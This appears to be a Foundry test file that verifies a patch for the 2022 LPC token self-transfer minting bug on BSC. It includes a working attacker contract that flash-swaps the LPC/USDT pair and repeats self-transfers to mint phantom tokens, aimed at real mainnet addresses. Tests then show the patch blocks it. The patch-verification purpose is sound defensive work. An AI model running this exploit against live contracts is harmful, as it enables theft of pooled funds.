// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the LPC self-transfer mint (BSC, July 2022).
//
// The fix (patch/fix.diff): LPC._transfer debits and credits the live `_balances` slots
// instead of writing back the `senderBalance` / `recipientBalance` snapshots read before
// the fees. On a self-transfer the credit now lands on top of the debit, so the balance
// drops by the fees instead of growing by 92% of `amount`. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/LPC.sol) compiled with the
// on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground
// runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2022-07-LPC_exp --match-path test/LPC_patch.sol -vv

interface ILPC {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPairLite {
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
    function getReserves() external view returns (uint112, uint112, uint32);
}

ILPC constant LPC = ILPC(0x1E813fA05739Bf145c1F182CB950dA7af046778d);
address constant PAIR = 0x2ecD8Ce228D534D8740617673F31b7541f6A0099;

/// The DeFiHackLabs attack from test/LPC_exp.sol (inline in the test there), moved into its
/// own contract so it can run against both versions.
contract LPCAttacker {
    function run() external {
        (uint256 reserve,,) = IPairLite(PAIR).getReserves();
        IPairLite(PAIR).swap(reserve - 1, 0, address(this), unicode"⚡💰");
    }

    function pancakeCall(address, uint256 amount0, uint256, bytes calldata) external {
        uint256 bal = LPC.balanceOf(address(this));
        for (uint8 i; i < 10; ++i) {
            LPC.transfer(address(this), bal);
        }
        uint256 paybackAmount = amount0 / 90 / 100 * 10_000;
        LPC.transfer(PAIR, paybackAmount);
    }
}

/// A contract holder: LPC pays dividends only to EOAs, so a contract's balance is exact.
contract Holder {
    function send(address to, uint256 amount) external {
        LPC.transfer(to, amount);
    }
}

contract LPCPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x1e813fa05739bf145c1f182cb950da7af046778d.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 19_852_596);
        vm.label(address(LPC), "LPC");
        vm.label(PAIR, "PancakeSwap LPC/USDT");
    }

    function _applyPatch() internal {
        vm.etch(address(LPC), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original code the attack mints ~12.17M LPC.
    function test_vulnerable_selfTransferMintsLPC() public {
        uint256 pairBefore = LPC.balanceOf(PAIR);
        LPCAttacker attacker = new LPCAttacker();
        attacker.run();
        emit log_named_decimal_uint("vulnerable: pair LPC before", pairBefore, 18);
        emit log_named_decimal_uint("vulnerable: attacker LPC", LPC.balanceOf(address(attacker)), 18);
        assertEq(LPC.balanceOf(address(attacker)), 12_174_642_273450718025425582, "phantom LPC minted");
    }

    /// The patched token: the same attack reverts on the second self-transfer, nothing is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairBefore = LPC.balanceOf(PAIR);
        uint256 supplyBefore = LPC.totalSupply();
        LPCAttacker attacker = new LPCAttacker();
        vm.expectRevert(bytes("ERC20: transfer amount exceeds balance"));
        attacker.run();
        emit log_named_decimal_uint("patched: pair LPC", LPC.balanceOf(PAIR), 18);
        emit log_named_decimal_uint("patched: attacker LPC", LPC.balanceOf(address(attacker)), 18);
        assertEq(LPC.balanceOf(address(attacker)), 0, "attacker keeps no LPC");
        assertEq(LPC.balanceOf(PAIR), pairBefore, "pair keeps its LPC");
        assertEq(LPC.totalSupply(), supplyBefore, "supply unchanged");
    }

    /// A self-transfer on the patched token costs the fees and mints nothing.
    function test_patched_selfTransferOnlyCostsFees() public {
        _applyPatch();
        Holder h = new Holder();
        vm.prank(PAIR);
        LPC.transfer(address(h), 100_000e18);
        uint256 before = LPC.balanceOf(address(h));
        h.send(address(h), before);
        uint256 afterBal = LPC.balanceOf(address(h));
        emit log_named_decimal_uint("patched: self-transfer before", before, 18);
        emit log_named_decimal_uint("patched: self-transfer after", afterBal, 18);
        // 8% fee: 1.5% feeTo, 2% dividends, 4.5% burned (no referral parent).
        assertEq(afterBal, before - before * 8 / 100, "balance drops by exactly the 8% fees");
    }

    /// Ordinary transfers between two holders still debit and credit the right amounts.
    function test_patched_transferBetweenHoldersStillWorks() public {
        _applyPatch();
        Holder a = new Holder();
        Holder b = new Holder();
        vm.prank(PAIR);
        LPC.transfer(address(a), 100_000e18);
        uint256 aBefore = LPC.balanceOf(address(a));
        uint256 amount = 50_000e18;
        a.send(address(b), amount);
        emit log_named_decimal_uint("patched: a after", LPC.balanceOf(address(a)), 18);
        emit log_named_decimal_uint("patched: b received", LPC.balanceOf(address(b)), 18);
        assertEq(LPC.balanceOf(address(a)), aBefore - amount, "sender debited the full amount");
        assertEq(LPC.balanceOf(address(b)), amount * 92 / 100, "recipient credited amount minus 8% fees");
    }
}
